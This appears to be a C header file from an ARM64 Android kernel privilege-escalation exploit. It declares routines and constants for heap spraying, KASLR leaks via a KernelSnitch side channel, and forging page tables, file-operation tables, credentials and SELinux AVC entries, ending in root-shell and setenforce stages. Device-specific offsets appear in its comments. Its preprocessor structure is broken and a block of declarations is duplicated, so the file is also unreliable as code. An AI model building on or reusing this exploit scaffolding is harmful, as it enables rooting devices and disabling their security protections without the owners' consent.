/* SPDX-License-Identifier: AGPL-3.0-only */
#ifndef COMMON_H
#define COMMON_H

#define _GNU_SOURCE
#define __ARM 1

#include "offset.h"

#define PAGE_SHIFT 12
#define PAGE_SIZE (1UL << PAGE_SHIFT)
#define KS_PAGE_SIZE 4096
#define KS_PAGE_MASK 0xfffULL

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/memfd.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "kernelsnitch/utils.h"

#define SKB_DATA_DELTA (-0xEC0LL)   /* 4.14: SKB_MAX_HEAD(0)=0x1000-SKB_DATA_ALIGN(shinfo=0x140)=0xEC0 */


#define MM_STRUCT_SZ 0x370       /* sizeof(struct mm_struct)（kmem_cache_create 参数） */
#define MM_ORDER 3
#define CORE 0
#define KSNITCH_COLLISIONS 6   /* 需要 5 个碰撞（4 约束，min-of-5 复测后假阳性 ~2e-4） */

#define ORDER3_SIZE (PAGE_SIZE << MM_ORDER)
#define PIPE_CANDIDATE_PAGES 8
#define SKB_SEND_SIZE (ORDER3_SIZE * 2)
#define FOPS_TABLE_OFF FOPS_OFF
#define SKB_FRAG_BIAS 0

#define FAKE_TASK_PRIO 120
#define FAKE_WAITER_PRIO 130

#define TASK_COMM_LEN 16
#define SELINUX_KERNEL_SID 1

#define KMALLOC_SHIFT_HIGH (PAGE_SHIFT + 1)
#define KMALLOC_BUCKETS (KMALLOC_SHIFT_HIGH + 1)
#define KMALLOC_CGROUP_TYPE 2
#define KMALLOC_PIPE_INDEX 11
#define KMALLOC_CACHE_SLOT(type, index) \
  (KMALLOC_CACHES + ((type) * KMALLOC_BUCKETS + (index)) * 8)
#define KMALLOC_CGROUP_PIPE_SLOT \
  KMALLOC_CACHE_SLOT(KMALLOC_CGROUP_TYPE, KMALLOC_PIPE_INDEX)


#define PIPE_MIN_PARTIAL 5
#define PIPE_CPU_PARTIAL 2
#define PIPE_PARTIAL_GROUPS \
  ((PIPE_MIN_PARTIAL + PIPE_CPU_PARTIAL - 1) / PIPE_CPU_PARTIAL)

#define P0_KERNEL_PHYS_DELTA (P0_KERNEL_PHYS_LOAD - P0_PHYS_OFFSET)
#define P0_DATA_ALIAS_CONST(image_addr) \
  (P0_PAGE_OFFSET | ((image_addr) - KIMAGE_TEXT_BASE + P0_KERNEL_PHYS_DELTA))

#define CONSUMER_CORE (CORE + 1)
#define PSELECT_ROUTE_NFDS 320
#define PSELECT_ENTER_DELAY_USEC 50000
#define PSELECT_TIMEOUT_SEC 20  /* wide enough that a delayed consumer still lands while T1 blocks */
#ifndef ROUTE_WAIT_SECONDS
#define ROUTE_WAIT_SECONDS 8
int oneflow_run(void);
int duoflow_run(void);
int rootsh_run(void);
int fopsboot_run(void);
int fopsboot2_run(void);
int rootloop_run(void);
int direct_escalation_run(void);
ssize_t read_timeout_ms(int fd, void *buf, size_t n, int ms);
uintptr_t spawn_dual_write_agent_and_leak(int *out_s1, int *out_s2,
                                          uintptr_t va1, size_t n1,
                                          uintptr_t va2, size_t n2,
                                          pid_t *out_pid);
int stage2_exec_run(uintptr_t slide);
void spray_release(void);
void spray_disable(void);

#endif
uintptr_t spawn_read_agent_and_leak(uintptr_t phys_va, pid_t *out_pid,
                                    int *out_rfd, size_t *out_fill);
uintptr_t spawn_write_agent_and_leak(uintptr_t phys_va, pid_t *out_pid,
                                    int *out_wfd);
int g6b_write_window(uintptr_t base, uintptr_t phys,
                     const void *data, size_t len);
int probe_page_mapping(uintptr_t base);
int dump_payload(const char *path, int payload_mode, uintptr_t base);
int pdump_run(void);
int chain_write_delay(uintptr_t base, uintptr_t target, uintptr_t value,
                      int reverse, int delay_us);
int wprobe_run(void);
int gate6b_leak_run(void);
int gate7_retention_run(void);
void y75_g7_trace(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
int y75_g7_trace_enabled(void);
int y75_perf_slide(uint64_t *out_slide);
int y75_perf_reg_probe(void);
int y75_perf_task_probe(void);
uintptr_t y75_perf_task_leak(void);
uintptr_t y75_perf_cred_leak(void);
uintptr_t y75_perf_pdb_leak(void);
int y75_perf_pdb_probe(void);
int y75_perf_type_probe(void);
int y75_perf_avc_leak(uint32_t *out_ssid, uint32_t *out_tsid,
                      uint32_t *out_tclass, int *out_votes);
int y75_perf_avc_probe(void);
int permmap_run(void);
int permfull_run(void);
int capmount_run(void);
int capbset_run(void);
int capd_run(void);
int capc_run(void);
int nodie_run(void);
int bread_run(void);
int rootshell_run(int argc, char **argv);
int su_run(int argc, char **argv);
int capget1_run(void);
int caprt_run(void);
int capget2_run(void);
int y75_perf_cred_probe(void);
int credswap_run(void);
int credzero_run(void);
/* Runtime linear-map aliases: p0_data_alias() uses leaked memstart_addr once known
 * (Y75 KASLR randomizes the linear map; compile-time PAGE_OFFSET/PHYS_OFFSET is
 *  wrong at runtime). Before the first leak it keeps the pre-KASLR value. */
#define SLIDE_NFULNL_LOGGER p0_data_alias(SLIDE_NFULNL_LOGGER_IMAGE)
#define SLIDE_LOGGERS_0_1 p0_data_alias(SLIDE_LOGGERS_0_1_IMAGE)
#define SLIDE_RANDOM_BOOT_ID_DATA p0_data_alias(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE)
#define SLIDE_INIT_TASK p0_data_alias(SLIDE_INIT_TASK_IMAGE)
#define SLIDE_ROOT_TASK_GROUP p0_data_alias(SLIDE_ROOT_TASK_GROUP_IMAGE)
#define SLIDE_SYSCTL_BOOTID p0_data_alias(SLIDE_SYSCTL_BOOTID_IMAGE)

/* 验证/攻击用的 mm_struct 字段与 fake-PGD 布局（PD2156 实测） */
#define MM_PGD_OFF 0x48ULL           /* check_and_switch_context: ldr x8,[mm,#0x48] */
#define PGD_PAGE_KERNEL_OFF 0x5000ULL
#define PGD_PAYLOAD_OFF (PGD_PAGE_KERNEL_OFF - SKB_DATA_DELTA)
#define PGD_BLOCK_FLAGS 0x751ULL            /* Y75 38.21.9 provenance: symbols/offsets_389.json pgtable.pgd_block_flags.
                                             * L1 block (bit0=1,bit1=0), AttrIndx=4 (MT_NORMAL, MAIR idx4=0xff WBWA from __cpu_setup@0xffffff800928756c).
                                             * AP[1]=1 bit6 EL0-accessible, AP[2]=0 bit7 writable, SH inner bits[9:8]=0b11, AF bit10=1.
                                             * NOT AP[2]-read-only. Value unchanged. */
/* Identity window used by the read/write agents: AP[2:1]=00 so both EL0
 * loads (LDTR, copy_from_user) and EL0 stores (STTR, copy_to_user) are
 * allowed. AP=01 (PGD_BLOCK_FLAGS) is read-only at EL0, which faults the
 * write direction. The agent mm is dedicated and hijacked, so EL0-writable
 * is harmless. */
#define PGD_IDENT_FLAGS (PGD_BLOCK_FLAGS & ~0xC0ULL)
extern uintptr_t agent_phys_target;
void y75_set_memstart_addr(uint64_t addr);
uint64_t y75_get_memstart_addr(void);
int y75_memstart_known(void);
extern int slide_write_done;

#define PAGE_PAYLOAD_FOPS 0
#define PAGE_PAYLOAD_SLIDE_FOPS 2  /* SLIDE 链布局 + fake fops 表 + fake PGD 表 */
#define PAGE_PAYLOAD_SLIDE 1
#define PAGE_PAYLOAD_EMPTY_PGD 3   /* SLIDE 链布局, but the fake PGD is an empty valid table
                                   * (all entries none): kernel walks allocate real tables,
                                   * so a hijacked mm stays safe for the session. */
#define PAGE_PAYLOAD_CRED 4         /* SLIDE chain layout + fake cred at FAKE_CRED_OFF */
#define PAGE_PAYLOAD_PERM 5         /* SLIDE chain layout + fake ebitmap node */
#define PAGE_PAYLOAD_AVC 6          /* SLIDE chain layout + fake avc_node for one tuple */
extern uint32_t avc_fake_ssid, avc_fake_tsid, avc_fake_tclass;
int avc1_run(void);

struct kernelsnitch_shared_state;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};





extern uintptr_t page_base;
extern uintptr_t fake_lock;
extern uintptr_t fake_w0;
extern uintptr_t fake_task;
extern uintptr_t fake_parent;
extern uintptr_t fake_right;
extern uintptr_t fake_left;
extern uintptr_t fake_fops;
extern uintptr_t fops_table_slide;
extern uintptr_t binwrite_target;

extern char ashmem_path[256];
extern int setgid_ret;
extern int setuid_ret;
extern int setenforce_ret;
extern int setenforce_errno;
extern uint64_t pipe_page_slab_cache[PIPE_CANDIDATE_PAGES];
extern uint32_t pipe_page_type[PIPE_CANDIDATE_PAGES];
extern char physrw_readback[64];
extern char physrw_after_write[64];
extern int kaslr_done;
extern int kaslr_step;
extern uint64_t kaslr_base;
extern uint64_t kaslr_slide;
extern char found_task_comm[TASK_COMM_LEN + 1];
extern int root_ready_pipe[2];


/* ksonly 诊断模式：只运行 KernelSnitch，不触发 UAF */
extern uintptr_t last_leaked_mm;
void log_meminfo(const char *tag);
extern int slide_write_active;
extern int slide_route_delay_usec;
extern uintptr_t slide_write_target;
extern uintptr_t slide_write_value;
extern int slide_write_reverse;
extern uintptr_t slide_write_task;
extern int ctrl_no_send;
uint64_t slide_write_test_run(void);
extern int g_probe_skip_lock_self;
void read_first_line(const char *path, char *buf, size_t len);
void log_startup_context(void);
void disable_rseq_for_thread(void);
long futex_op(
    uint32_t *uaddr, int op, uint32_t val,
    const struct timespec *timeout, uint32_t *uaddr2, uint32_t val3);
long sched_setattr_tid(int tid, int nice_value);
uintptr_t p0_data_alias(uintptr_t image_addr);
uintptr_t data_addr(uintptr_t image_addr);
uintptr_t kaslr_image_addr(uintptr_t image_addr);
uintptr_t text_addr(uintptr_t image_addr);
void put64(unsigned char *p, size_t off, uint64_t value);
void put32(unsigned char *p, size_t off, uint32_t value);
void put_fake_fops_table(unsigned char *p, size_t off);
pid_t clone_child(void);
int open_memfd(pid_t child);
int prepare_skb_payload(uintptr_t base, int payload_mode);
uintptr_t prepare_controlled_page(int payload_mode);

void fdset_put_word(fd_set *set, int word, uint64_t value);

int slide_pselect_words_per_set(void);
int slide_pselect_global_word(int waiter_word);
int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value);
void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name);
void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex);
void open_slide_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd);
void slide_pselect_stack_copy(void);
int hex_value(char c);
uint64_t slide_read_stext(void);
uint64_t slide_child_leak_stext(void);




int oneflow_run(void);
int duoflow_run(void);
int rootsh_run(void);
int fopsboot_run(void);
int fopsboot2_run(void);
int rootloop_run(void);
int direct_escalation_run(void);
ssize_t read_timeout_ms(int fd, void *buf, size_t n, int ms);
uintptr_t spawn_dual_write_agent_and_leak(int *out_s1, int *out_s2,
                                          uintptr_t va1, size_t n1,
                                          uintptr_t va2, size_t n2,
                                          pid_t *out_pid);
int stage2_exec_run(uintptr_t slide);
void spray_release(void);
void spray_disable(void);

#endif
